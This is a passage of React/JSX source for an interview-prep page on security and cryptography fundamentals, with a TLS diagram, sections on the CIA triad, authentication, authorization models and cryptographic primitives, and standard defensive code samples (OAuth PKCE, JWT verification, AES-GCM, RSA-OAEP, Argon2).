        <text x={340} y={108} textAnchor="middle" fill="#3b82f6" fontSize={10} fontWeight={600}>ClientHello: TLS version, cipher suites,</text>
        <text x={340} y={120} textAnchor="middle" fill="#93c5fd" fontSize={9}>key share (ECDHE), random</text>

        {/* Step 2: ServerHello + Certificate */}
        <motion.line x1={585} y1={165} x2={115} y2={195} stroke="#8b5cf6" strokeWidth={2} markerEnd="url(#tls-arrow)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 0.5, duration: 0.5 }} viewport={{ once: true }} />
        <motion.rect x={180} y={155} width={320} height={50} rx={6}
          fill={hoveredStep === 'serverhello' ? '#2d1b69' : '#1e293b'}
          stroke="#8b5cf6" strokeWidth={1} cursor="pointer"
          onMouseEnter={() => setHoveredStep('serverhello')} onMouseLeave={() => setHoveredStep(null)}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 0.5 }} viewport={{ once: true }} />
        <text x={340} y={173} textAnchor="middle" fill="#8b5cf6" fontSize={10} fontWeight={600}>ServerHello: chosen cipher, key share</text>
        <text x={340} y={186} textAnchor="middle" fill="#c4b5fd" fontSize={9}>Certificate + CertificateVerify</text>
        <text x={340} y={199} textAnchor="middle" fill="#c4b5fd" fontSize={9}>Finished (server handshake complete)</text>

        {/* Key derivation box */}
        <motion.rect x={240} y={225} width={220} height={30} rx={6}
          fill="#1e293b" stroke="#f59e0b" strokeWidth={1}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 0.7 }} viewport={{ once: true }} />
        <text x={350} y={244} textAnchor="middle" fill="#f59e0b" fontSize={10} fontWeight={600}>Key Derivation (HKDF) from shared secret</text>

        {/* Step 3: Client Finished */}
        <motion.line x1={115} y1={280} x2={585} y2={310} stroke="#3b82f6" strokeWidth={2} markerEnd="url(#tls-arrow-blue)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 0.8, duration: 0.5 }} viewport={{ once: true }} />
        <motion.rect x={220} y={272} width={260} height={28} rx={6}
          fill={hoveredStep === 'finished' ? '#1e3a5f' : '#1e293b'}
          stroke="#3b82f6" strokeWidth={1} cursor="pointer"
          onMouseEnter={() => setHoveredStep('finished')} onMouseLeave={() => setHoveredStep(null)}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 0.8 }} viewport={{ once: true }} />
        <text x={350} y={291} textAnchor="middle" fill="#3b82f6" fontSize={10} fontWeight={600}>Client Finished (verifies server cert)</text>

        {/* 1-RTT label */}
        <rect x={20} y={95} width={50} height={210} rx={4} fill="none" stroke="#f59e0b" strokeWidth={1} strokeDasharray="4 3" />
        <text x={45} y={200} textAnchor="middle" fill="#f59e0b" fontSize={10} fontWeight={700} transform="rotate(-90, 45, 200)">1-RTT</text>

        {/* Step 4: Encrypted data */}
        <motion.line x1={115} y1={340} x2={585} y2={360} stroke="#10b981" strokeWidth={2.5} markerEnd="url(#tls-arrow-green)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 1.0, duration: 0.5 }} viewport={{ once: true }} />
        <motion.rect x={230} y={332} width={240} height={28} rx={6}
          fill="#0f2922" stroke="#10b981" strokeWidth={1.5}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 1.0 }} viewport={{ once: true }} />
        <text x={350} y={350} textAnchor="middle" fill="#10b981" fontSize={11} fontWeight={700}>Encrypted Application Data</text>

        {/* Encrypted response */}
        <motion.line x1={585} y1={390} x2={115} y2={410} stroke="#10b981" strokeWidth={2.5} markerEnd="url(#tls-arrow-green)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 1.2, duration: 0.5 }} viewport={{ once: true }} />
        <motion.rect x={230} y={382} width={240} height={28} rx={6}
          fill="#0f2922" stroke="#10b981" strokeWidth={1.5}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 1.2 }} viewport={{ once: true }} />
        <text x={350} y={400} textAnchor="middle" fill="#10b981" fontSize={11} fontWeight={700}>Encrypted Response Data</text>

        {/* Session keys */}
        <text x={350} y={450} textAnchor="middle" fill="#64748b" fontSize={9}>Forward Secrecy: Ephemeral ECDHE keys discarded after session</text>
        <text x={350} y={465} textAnchor="middle" fill="#64748b" fontSize={9}>0-RTT available for session resumption (with replay risk)</text>
      </svg>
    </div>
  );
}

/* ═════════════════════════════════════════════════════════════════════
   MAIN COMPONENT
   ═════════════════════════════════════════════════════════════════════ */
function SecurityFundamentals() {
  const [activeSection, setActiveSection] = useState('summary');

  useEffect(() => {
    const observer = new IntersectionObserver(
      (entries) => {
        entries.forEach((entry) => {
          if (entry.isIntersecting) {
            setActiveSection(entry.target.id);
          }
        });
      },
      { rootMargin: '-100px 0px -60% 0px' }
    );
    tocItems.forEach((item) => {
      const el = document.getElementById(item.id);
      if (el) observer.observe(el);
    });
    return () => observer.disconnect();
  }, []);

  return (
    <div className="page">
      <div className="container" style={{ display: 'flex', gap: 40, alignItems: 'flex-start' }}>
        {/* ─── Table of Contents ─── */}
        <aside style={{ width: 220, flexShrink: 0, position: 'sticky', top: 'calc(var(--nav-height) + 24px)' }} className="toc-sidebar">
          <style>{`@media (max-width: 1024px) { .toc-sidebar { display: none !important; } }`}</style>
          <div className="toc">
            <div className="toc__title">On This Page</div>
            <ul className="toc__list">
              {tocItems.map((item) => (
                <li key={item.id}>
                  <a
                    href={`#${item.id}`}
                    className={activeSection === item.id ? 'active' : ''}
                    onClick={(e) => {
                      e.preventDefault();
                      document.getElementById(item.id)?.scrollIntoView({ behavior: 'smooth' });
                    }}
                  >
                    {item.label}
                  </a>
                </li>
              ))}
            </ul>
          </div>
        </aside>

        {/* ─── Main Content ─── */}
        <main className="problem-detail" style={{ flex: 1, minWidth: 0 }}>
          <Link to="/problems" className="back-link">&larr; Back to Problems</Link>

          <motion.div
            className="problem-detail__header"
            initial={{ opacity: 0, y: 20 }}
            animate={{ opacity: 1, y: 0 }}
            transition={{ duration: 0.5 }}
          >
            <span className="problem-detail__difficulty problem-detail__difficulty--hard">Advanced</span>
            <h1 className="problem-detail__title">Security & Cryptography Fundamentals</h1>
            <div className="problem-detail__meta">
              <span className="problem-detail__meta-item">📖 85 min read</span>
              <span className="problem-detail__meta-item">🏢 Google, Meta, Amazon, Microsoft, Cloudflare</span>
              <span className="problem-detail__meta-item">🎯 Interview Prep</span>
            </div>
            <div className="tags-container">
              <span className="tag tag--system-design">Security</span>
              <span className="tag tag--distributed">Cryptography</span>
              <span className="tag tag--cloud">Zero Trust</span>
              <span className="tag tag--scalability">OWASP</span>
              <span className="tag tag--api">API Security</span>
            </div>
          </motion.div>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 1: SUMMARY
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="summary">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">📋</span> Quick Summary
              </h2>
              <div className="summary-box">
                <div className="summary-box__title">Security & Cryptography Fundamentals at a Glance</div>
                <div className="summary-box__content">
                  <div className="summary-box__item">
                    <span className="summary-box__item-label">What</span>
                    <span className="summary-box__item-value">
                      Comprehensive preparation guide covering the CIA triad, authentication and authorization, cryptographic primitives (symmetric, asymmetric, hashing), TLS/mTLS, OWASP Top 10, injection attacks, secure coding practices, secrets management, zero trust architecture, API security, container security, and incident response for security-focused engineering roles.
                    </span>
                  </div>
                  <div className="summary-box__item">
                    <span className="summary-box__item-label">Why</span>
                    <span className="summary-box__item-value">
                      Security is no longer optional -- it is foundational. Every modern system engineer needs to understand threat modeling, secure-by-design principles, and how to protect data at rest and in transit. Breaches cost organizations an average of $4.45 million (IBM 2023), making security expertise a top hiring priority at every major tech company.
                    </span>
                  </div>
                  <div className="summary-box__item">
                    <span className="summary-box__item-label">Scale</span>
                    <span className="summary-box__item-value">
                      Billions of authentication events daily, millions of TLS handshakes per second, petabytes of encrypted data at rest, thousands of vulnerabilities disclosed annually, sub-millisecond cryptographic operations at scale.
                    </span>
                  </div>
                  <div className="summary-box__item">
                    <span className="summary-box__item-label">Key Concepts</span>
                    <span className="summary-box__item-value">
                      CIA triad, OAuth 2.0, OIDC, JWT, RBAC/ABAC, AES-256, RSA, ECC, SHA-256, bcrypt, Argon2, TLS 1.3, mTLS, PKI, OWASP Top 10, SQL injection, XSS, CSRF, SSRF, CSP, CORS, HashiCorp Vault, zero trust, SIEM, MITRE ATT&CK, SBOM.
                    </span>
                  </div>
                </div>
              </div>

              <div className="note note--info">
                <span className="note__icon">💡</span>
                <div className="note__content">
                  This guide is organized from foundational security principles through advanced operational security topics. Each section includes theory, practical examples, code snippets, comparison tables, and interview-style questions. Use the table of contents to navigate to the areas where you need the most preparation.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 2: CIA TRIAD
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="cia-triad">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🛡️</span> CIA Triad
              </h2>

              <p>
                The CIA triad is the foundational model for information security. Every security control, policy, and architectural decision can be mapped back to one or more of these three pillars: <strong>Confidentiality</strong>, <strong>Integrity</strong>, and <strong>Availability</strong>.
              </p>

              <h3>Confidentiality</h3>
              <p>
                Confidentiality ensures that information is accessible only to authorized individuals, processes, or systems. It protects sensitive data from unauthorized disclosure. A breach of confidentiality means someone who should not have access to data has obtained it.
              </p>
              <ul>
                <li><strong>Encryption at rest:</strong> AES-256 for databases, disk encryption (LUKS, BitLocker, FileVault). Protects data if physical media is stolen.</li>
                <li><strong>Encryption in transit:</strong> TLS 1.3 for all network communication. Prevents eavesdropping on data moving between systems.</li>
                <li><strong>Access control:</strong> RBAC, ABAC, and least privilege principle. Only authorized users/services can read sensitive data.</li>
                <li><strong>Data classification:</strong> Label data as public, internal, confidential, or restricted. Apply controls proportional to sensitivity.</li>
                <li><strong>Examples of confidentiality breaches:</strong> Database dumps posted online, unencrypted PII in logs, S3 buckets left public, credentials exposed in Git repositories.</li>
              </ul>

              <h3>Integrity</h3>
              <p>
                Integrity ensures that data is accurate, consistent, and has not been tampered with during storage or transmission. It guarantees that information can be trusted and has not been modified by unauthorized parties.
              </p>
              <ul>
                <li><strong>Cryptographic hashing:</strong> SHA-256 checksums verify file integrity. Any modification changes the hash completely (avalanche effect).</li>
                <li><strong>Digital signatures:</strong> RSA/ECDSA signatures prove both integrity and authenticity. Used in code signing, SSL certificates, and JWTs.</li>
                <li><strong>Message authentication codes (MACs):</strong> HMAC-SHA256 verifies both integrity and that the sender possesses the shared secret key.</li>
                <li><strong>Database integrity:</strong> Foreign key constraints, checksums, write-ahead logs, and transaction isolation (ACID properties).</li>
                <li><strong>Examples of integrity breaches:</strong> Man-in-the-middle attacks modifying API responses, SQL injection altering database records, supply chain attacks injecting malicious code into dependencies.</li>
              </ul>

              <h3>Availability</h3>
              <p>
                Availability ensures that authorized users have reliable and timely access to information and resources when needed. Systems must be resilient against both accidental failures and intentional attacks.
              </p>
              <ul>
                <li><strong>DDoS protection:</strong> Rate limiting, CDN-based mitigation (Cloudflare, AWS Shield), anycast routing to absorb volumetric attacks.</li>
                <li><strong>Redundancy:</strong> Multi-AZ and multi-region deployments, database replication, load balancing across healthy instances.</li>
                <li><strong>Backup and recovery:</strong> Regular backups with tested restore procedures, RPO/RTO targets, immutable backup storage to prevent ransomware.</li>
                <li><strong>Monitoring:</strong> Health checks, synthetic monitoring, alerting on degraded performance before it becomes an outage.</li>
                <li><strong>Examples of availability breaches:</strong> Ransomware encrypting production systems, DDoS attacks taking services offline, misconfigured deployments causing cascading failures, insider threat deleting critical infrastructure.</li>
              </ul>

              <div className="table-responsive">
                <table className="comparison-table">
                  <thead>
                    <tr>
                      <th>Pillar</th>
                      <th>Goal</th>
                      <th>Threats</th>
                      <th>Controls</th>
                      <th>Real-World Example</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td><strong>Confidentiality</strong></td>
                      <td>Prevent unauthorized data disclosure</td>
                      <td>Eavesdropping, data leaks, social engineering</td>
                      <td>Encryption, access control, data classification</td>
                      <td>Equifax breach (2017): 147M records exposed</td>
                    </tr>
                    <tr>
                      <td><strong>Integrity</strong></td>
                      <td>Prevent unauthorized data modification</td>
                      <td>MITM attacks, SQL injection, malware</td>
                      <td>Hashing, digital signatures, audit logs</td>
                      <td>SolarWinds attack (2020): supply chain compromise</td>
                    </tr>
                    <tr>
                      <td><strong>Availability</strong></td>
                      <td>Ensure reliable access to resources</td>
                      <td>DDoS, ransomware, hardware failure</td>
                      <td>Redundancy, backups, DDoS mitigation</td>
                      <td>AWS us-east-1 outage (2021): cascading failures</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              <div className="note note--tip">
                <span className="note__icon">💡</span>
                <div className="note__content">
                  <strong>Interview Tip:</strong> When discussing security design, always frame your answer around the CIA triad. For example: "This encryption ensures confidentiality, the HMAC verifies integrity, and our multi-region deployment provides availability." Interviewers look for structured security thinking.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 3: AUTHENTICATION METHODS
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="authentication-methods">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🔐</span> Authentication Methods
              </h2>

              <p>
                Authentication answers the question: <strong>"Who are you?"</strong> It is the process of verifying the identity of a user, device, or system. Strong authentication is the first line of defense in any security architecture.
              </p>

              <h3>Authentication Factors</h3>
              <ul>
                <li><strong>Something you know:</strong> Passwords, PINs, security questions (weakest factor -- vulnerable to phishing, brute force, credential stuffing)</li>
                <li><strong>Something you have:</strong> Hardware tokens (YubiKey), TOTP apps (Google Authenticator), SMS codes (vulnerable to SIM swap)</li>
                <li><strong>Something you are:</strong> Biometrics -- fingerprint, face recognition, iris scan (convenient but irrevocable if compromised)</li>
                <li><strong>Somewhere you are:</strong> IP-based geolocation, network-based context (supplementary factor)</li>
                <li><strong>Something you do:</strong> Behavioral biometrics -- typing patterns, mouse movements, gait analysis</li>
              </ul>

              <OAuthFlowDiagram />

              <h3>OAuth 2.0 and OpenID Connect</h3>
              <p>
                <strong>OAuth 2.0</strong> is an authorization framework (not authentication) that enables third-party applications to access resources on behalf of a user without sharing credentials. <strong>OpenID Connect (OIDC)</strong> is an identity layer built on top of OAuth 2.0 that adds authentication. Together, they are the standard for modern web and mobile authentication.
              </p>

              <div className="code-block">
{`// OAuth 2.0 Authorization Code Flow with PKCE (recommended for all clients)
// Step 1: Generate PKCE challenge
const crypto = require('crypto');
const codeVerifier = crypto.randomBytes(32).toString('base64url');
const codeChallenge = crypto
  .createHash('sha256')
  .update(codeVerifier)
  .digest('base64url');

// Step 2: Redirect user to authorization endpoint
const authUrl = new URL('https://auth.example.com/authorize');
authUrl.searchParams.set('response_type', 'code');
authUrl.searchParams.set('client_id', 'my-app');
authUrl.searchParams.set('redirect_uri', 'https://myapp.com/callback');
authUrl.searchParams.set('scope', 'openid profile email');
authUrl.searchParams.set('state', crypto.randomBytes(16).toString('hex'));
authUrl.searchParams.set('code_challenge', codeChallenge);
authUrl.searchParams.set('code_challenge_method', 'S256');

// Step 3: Exchange auth code for tokens (server-side)
const tokenResponse = await fetch('https://auth.example.com/token', {
  method: 'POST',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
  body: new URLSearchParams({
    grant_type: 'authorization_code',
    code: authorizationCode,
    redirect_uri: 'https://myapp.com/callback',
    client_id: 'my-app',
    code_verifier: codeVerifier, // PKCE verification
  }),
});
const { access_token, id_token, refresh_token } = await tokenResponse.json();`}
              </div>

              <h3>JWT (JSON Web Tokens)</h3>
              <p>
                JWTs are self-contained tokens that carry claims (user identity, roles, expiration) in a signed and optionally encrypted JSON payload. They consist of three parts: Header, Payload, and Signature, encoded as base64url(header).base64url(payload).signature.
              </p>

              <div className="code-block">
{`// JWT structure and validation
const jwt = require('jsonwebtoken');

// JWT creation (server-side, after authentication)
const token = jwt.sign(
  {
    sub: 'user-123',           // Subject (user ID)
    email: 'user@example.com',
    roles: ['admin', 'editor'],
    iat: Math.floor(Date.now() / 1000),       // Issued at
    exp: Math.floor(Date.now() / 1000) + 3600 // Expires in 1 hour
  },
  process.env.JWT_SECRET,  // Use RS256 with private key in production
  { algorithm: 'HS256' }   // HS256 for symmetric, RS256 for asymmetric
);

// JWT verification (on every API request)
try {
  const decoded = jwt.verify(token, process.env.JWT_SECRET, {
    algorithms: ['HS256'],   // Explicitly whitelist algorithms
    issuer: 'auth.example.com',
    audience: 'api.example.com',
  });
  // decoded.sub, decoded.roles available
} catch (err) {
  // TokenExpiredError, JsonWebTokenError, NotBeforeError
  return res.status(401).json({ error: 'Invalid token' });
}`}
              </div>

              <h3>SAML 2.0</h3>
              <p>
                Security Assertion Markup Language (SAML) is an XML-based protocol for exchanging authentication and authorization data between an Identity Provider (IdP) and a Service Provider (SP). It is commonly used in enterprise SSO (Single Sign-On) scenarios with providers like Okta, Azure AD, and OneLogin.
              </p>

              <div className="table-responsive">
                <table className="comparison-table">
                  <thead>
                    <tr>
                      <th>Method</th>
                      <th>Security Level</th>
                      <th>Complexity</th>
                      <th>Primary Use Cases</th>
                      <th>Limitations</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td><strong>Passwords</strong></td>
                      <td>Low (alone)</td>
                      <td>Low</td>
                      <td>Basic web login, legacy systems</td>
                      <td>Phishing, reuse, brute force, credential stuffing</td>
                    </tr>
                    <tr>
                      <td><strong>MFA (TOTP)</strong></td>
                      <td>High</td>
                      <td>Medium</td>
                      <td>Consumer apps, corporate access</td>
                      <td>SIM swap (SMS), phishing relay for TOTP</td>
                    </tr>
                    <tr>
                      <td><strong>FIDO2 / WebAuthn</strong></td>
                      <td>Very High</td>
                      <td>Medium-High</td>
                      <td>Phishing-resistant passwordless</td>
                      <td>Device dependency, recovery complexity</td>
                    </tr>
                    <tr>
                      <td><strong>OAuth 2.0 + OIDC</strong></td>
                      <td>High</td>
                      <td>High</td>
                      <td>Delegated auth, social login, SPA/mobile</td>
                      <td>Complex flows, token management</td>
                    </tr>
                    <tr>
                      <td><strong>SAML 2.0</strong></td>
                      <td>High</td>
                      <td>High</td>
                      <td>Enterprise SSO, B2B federation</td>
                      <td>XML complexity, not suited for mobile/SPA</td>
                    </tr>
                    <tr>
                      <td><strong>JWT (Bearer)</strong></td>
                      <td>Medium-High</td>
                      <td>Medium</td>
                      <td>API authentication, microservices</td>
                      <td>Cannot be revoked easily, size grows with claims</td>
                    </tr>
                    <tr>
                      <td><strong>API Keys</strong></td>
                      <td>Low-Medium</td>
                      <td>Low</td>
                      <td>Service-to-service, developer APIs</td>
                      <td>No user identity, often leaked in code</td>
                    </tr>
                    <tr>
                      <td><strong>mTLS Certificates</strong></td>
                      <td>Very High</td>
                      <td>High</td>
                      <td>Service mesh, zero trust, B2B APIs</td>
                      <td>Certificate lifecycle management complexity</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              <div className="note note--warning">
                <span className="note__icon">⚠️</span>
                <div className="note__content">
                  <strong>Security Warning:</strong> Never use the "none" algorithm in JWTs. Always validate the "alg" header server-side. A common attack involves changing the algorithm from RS256 to HS256 and signing with the public key, which the server may accept if it does not enforce the expected algorithm. Always whitelist algorithms explicitly.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 4: AUTHORIZATION MODELS
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="authorization-models">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🔑</span> Authorization Models
              </h2>

              <p>
                Authorization answers the question: <strong>"What are you allowed to do?"</strong> After authentication confirms identity, authorization determines which resources and actions are permitted. Choosing the right authorization model depends on the complexity of your access control requirements.
              </p>

              <h3>RBAC (Role-Based Access Control)</h3>
              <p>
                RBAC assigns permissions to roles, and users are assigned to roles. It is the most widely used authorization model due to its simplicity and manageability. Roles represent job functions (admin, editor, viewer), and permissions are grouped logically.
              </p>

              <div className="code-block">
{`// RBAC implementation example
const roles = {
  admin:  ['read', 'write', 'delete', 'manage_users', 'view_audit_logs'],
  editor: ['read', 'write'],
  viewer: ['read'],
};

function checkPermission(userRole, requiredPermission) {
  const permissions = roles[userRole] || [];
  return permissions.includes(requiredPermission);
}

// Express middleware
function requirePermission(permission) {
  return (req, res, next) => {
    if (!checkPermission(req.user.role, permission)) {
      return res.status(403).json({ error: 'Forbidden' });
    }
    next();
  };
}

// Usage
app.delete('/api/posts/:id', requirePermission('delete'), deletePost);`}
              </div>

              <h3>ABAC (Attribute-Based Access Control)</h3>
              <p>
                ABAC makes access decisions based on attributes of the user, resource, action, and environment. It is more flexible than RBAC and can express complex policies like "managers can approve expenses under $10,000 during business hours."
              </p>

              <div className="code-block">
{`// ABAC policy evaluation example
function evaluatePolicy(subject, resource, action, environment) {
  const policies = [
    {
      name: 'managers-approve-expenses',
      condition: (s, r, a, e) =>
        s.role === 'manager' &&
        a === 'approve' &&
        r.type === 'expense' &&
        r.amount <= 10000 &&
        e.hour >= 9 && e.hour <= 17,
    },
    {
      name: 'owners-can-edit-own-resources',
      condition: (s, r, a, e) =>
        a === 'edit' &&
        r.ownerId === s.userId,
    },
    {
      name: 'admins-full-access',
      condition: (s, r, a, e) => s.role === 'admin',
    },
  ];

  return policies.some(p => p.condition(subject, resource, action, environment));
}`}
              </div>

              <h3>ReBAC (Relationship-Based Access Control)</h3>
              <p>
                ReBAC determines access based on relationships between entities in a graph. For example, "users can view a document if they are a member of a team that owns the folder containing the document." Google Zanzibar powers Google Drive, YouTube, and other Google products using this model.
              </p>

              <div className="code-block">
{`// ReBAC example (Zanzibar-style tuple-based authorization)
// Relationships stored as tuples: (object, relation, subject)
const tuples = [
  { object: 'doc:readme', relation: 'owner', subject: 'user:alice' },
  { object: 'folder:engineering', relation: 'viewer', subject: 'team:backend' },
  { object: 'team:backend', relation: 'member', subject: 'user:bob' },
  { object: 'doc:readme', relation: 'parent', subject: 'folder:engineering' },
];

// Check: Can user:bob view doc:readme?
// 1. bob is member of team:backend
// 2. team:backend is viewer of folder:engineering
// 3. doc:readme is in folder:engineering
// Result: YES (through transitive relationship)

// Open source implementations: SpiceDB (Authzed), OpenFGA (Okta),
// Ory Keto, Warrant`}
              </div>

              <div className="table-responsive">
                <table className="comparison-table">
                  <thead>
                    <tr>
                      <th>Model</th>
                      <th>How Access is Determined</th>
                      <th>Complexity</th>
                      <th>Scalability</th>
                      <th>Best For</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td><strong>RBAC</strong></td>
                      <td>User role maps to permissions</td>
                      <td>Low</td>
                      <td>Good (roles are finite)</td>
                      <td>Enterprise apps, simple access control</td>
                    </tr>
                    <tr>
                      <td><strong>ABAC</strong></td>
                      <td>Attributes of user, resource, context</td>
                      <td>High</td>
                      <td>Excellent (dynamic evaluation)</td>
                      <td>Complex policies, regulatory compliance</td>
                    </tr>
                    <tr>
                      <td><strong>ACL</strong></td>
                      <td>Direct subject-to-object permission</td>
                      <td>Low</td>
                      <td>Poor (O(n) per object)</td>
                      <td>File systems, small-scale resources</td>
                    </tr>
                    <tr>
                      <td><strong>ReBAC</strong></td>
                      <td>Relationships in an entity graph</td>
                      <td>High</td>
                      <td>Excellent (graph traversal)</td>
                      <td>Social networks, collaborative tools, multi-tenant SaaS</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              <div className="note note--info">
                <span className="note__icon">💡</span>
                <div className="note__content">
                  <strong>Interview Insight:</strong> Many real-world systems combine models. For example, Kubernetes uses RBAC for cluster-level access, while Google Drive uses ReBAC (Zanzibar) for fine-grained file sharing. Be prepared to discuss when to use each and how to layer them.
                </div>
              </div>
            </div>
          </AnimatedSection>

          {/* ═══════════════════════════════════════════════════════════
              SECTION 5: CRYPTOGRAPHY BASICS
              ═══════════════════════════════════════════════════════════ */}
          <AnimatedSection id="cryptography-basics">
            <div className="content-section">
              <h2 className="content-section__title">
                <span className="content-section__title-icon">🔒</span> Cryptography Basics
              </h2>

              <EncryptionTypesDiagram />

              <h3>Symmetric Encryption</h3>
              <p>
                Symmetric encryption uses the <strong>same key</strong> for both encryption and decryption. It is fast and efficient for encrypting large amounts of data. The primary challenge is key distribution -- how do two parties securely share the secret key?
              </p>

              <div className="code-block">
{`# AES-256-GCM encryption (authenticated encryption)
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import os

# Generate a 256-bit key
key = AESGCM.generate_key(bit_length=256)

# Encrypt
aesgcm = AESGCM(key)
nonce = os.urandom(12)  # 96-bit nonce (NEVER reuse with same key!)
plaintext = b"Sensitive data to encrypt"
associated_data = b"authenticated-but-not-encrypted-metadata"

ciphertext = aesgcm.encrypt(nonce, plaintext, associated_data)
# ciphertext includes authentication tag (GCM provides AEAD)

# Decrypt
decrypted = aesgcm.decrypt(nonce, ciphertext, associated_data)
assert decrypted == plaintext

# Key points:
# - GCM mode provides both confidentiality AND integrity (AEAD)
# - Never reuse a nonce with the same key
# - AES-256 is approved for TOP SECRET by NSA
# - ChaCha20-Poly1305 is faster on devices without AES-NI`}
              </div>

              <h3>Asymmetric Encryption</h3>
              <p>
                Asymmetric encryption uses a <strong>key pair</strong>: a public key (shared freely) and a private key (kept secret). Data encrypted with the public key can only be decrypted by the corresponding private key. It solves the key distribution problem but is 100-1000x slower than symmetric encryption.
              </p>

              <div className="code-block">
{`# RSA key generation and encryption
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes

# Generate RSA key pair
private_key = rsa.generate_private_key(
    public_exponent=65537,
    key_size=2048  # Use 4096 for long-term security
)
public_key = private_key.public_key()

# Encrypt with public key (anyone can do this)
ciphertext = public_key.encrypt(
    b"Secret message",
    padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA256()),
        algorithm=hashes.SHA256(),
        label=None
    )
)

# Decrypt with private key (only key holder)
plaintext = private_key.decrypt(
    ciphertext,
    padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA256()),
        algorithm=hashes.SHA256(),
        label=None
    )
)

# In practice: asymmetric is used to exchange a symmetric key (hybrid)
# TLS does exactly this: ECDHE key exchange -> AES session key`}
              </div>

              <h3>Hashing</h3>
              <p>
                Cryptographic hash functions produce a fixed-size output (digest) from arbitrary input. They are <strong>one-way</strong> (cannot reverse), <strong>deterministic</strong> (same input always produces same output), and <strong>collision-resistant</strong> (infeasible to find two inputs with the same hash).
              </p>

              <div className="code-block">
{`# Password hashing with Argon2 (recommended) and bcrypt
import argon2
import bcrypt

# Argon2id (recommended for password hashing - memory-hard)
ph = argon2.PasswordHasher(
    time_cost=3,        # Number of iterations
    memory_cost=65536,  # 64 MB memory usage
    parallelism=4,      # 4 threads
    hash_len=32,        # 256-bit output
    type=argon2.Type.ID # Argon2id (resistant to both side-channel and GPU)
)
hash_result = ph.hash("user_password")

# Verify password
try:
    ph.verify(hash_result, "user_password")  # Returns True
    if ph.check_needs_rehash(hash_result):
        new_hash = ph.hash("user_password")
except argon2.exceptions.VerifyMismatchError:
    print("Invalid password")

# bcrypt (widely used, simpler API)
salt = bcrypt.gensalt(rounds=12)  # 2^12 iterations
hashed = bcrypt.hashpw(b"user_password", salt)
bcrypt.checkpw(b"user_password", hashed)  # Returns True`}
              </div>

              <div className="table-responsive">
                <table className="comparison-table">
                  <thead>
                    <tr>
                      <th>Algorithm</th>
                      <th>Type</th>
                      <th>Key Size</th>
                      <th>Speed</th>
                      <th>Use Cases</th>
                      <th>Notes</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td><strong>AES-256</strong></td>
                      <td>Symmetric</td>
                      <td>256 bits</td>
                      <td>Very Fast</td>
                      <td>Data encryption, disk encryption, TLS</td>
                      <td>Gold standard symmetric cipher</td>
                    </tr>
                    <tr>
                      <td><strong>ChaCha20-Poly1305</strong></td>
                      <td>Symmetric</td>
                      <td>256 bits</td>
                      <td>Very Fast</td>
                      <td>Mobile TLS, WireGuard VPN</td>
                      <td>Faster than AES without hardware acceleration</td>
                    </tr>
                    <tr>
                      <td><strong>RSA</strong></td>
                      <td>Asymmetric</td>
                      <td>2048-4096 bits</td>
                      <td>Slow</td>
                      <td>Key exchange, digital signatures, TLS</td>
                      <td>Large keys, well-studied, quantum-vulnerable</td>
                    </tr>
                    <tr>
                      <td><strong>ECC (P-256)</strong></td>
                      <td>Asymmetric</td>
                      <td>256 bits</td>
                      <td>Medium</td>
                      <td>TLS, mobile, IoT, code signing</td>
                      <td>256-bit ECC equivalent to 3072-bit RSA</td>
                    </tr>
                    <tr>
                      <td><strong>Ed25519</strong></td>
                      <td>Asymmetric (Signatures)</td>
                      <td>256 bits</td>
                      <td>Fast</td>
                      <td>SSH keys, code signing, blockchain</td>
                      <td>Deterministic signatures, no nonce issues</td>
                    </tr>
                    <tr>
                      <td><strong>X25519</strong></td>
                      <td>Key Exchange</td>
                      <td>256 bits</td>
                      <td>Fast</td>
                      <td>TLS 1.3, Signal Protocol, WireGuard</td>
                      <td>ECDHE key agreement, forward secrecy</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              <h3>Hashing Algorithm Comparison</h3>
              <div className="table-responsive">
                <table className="comparison-table">
                  <thead>
                    <tr>
                      <th>Algorithm</th>
                      <th>Output Size</th>
                      <th>Speed</th>
                      <th>Purpose</th>
                      <th>Security Status</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td><strong>MD5</strong></td>
                      <td>128 bits</td>
                      <td>Very Fast</td>
                      <td>Checksums (legacy)</td>
                      <td>BROKEN -- collisions trivial</td>
                    </tr>
                    <tr>
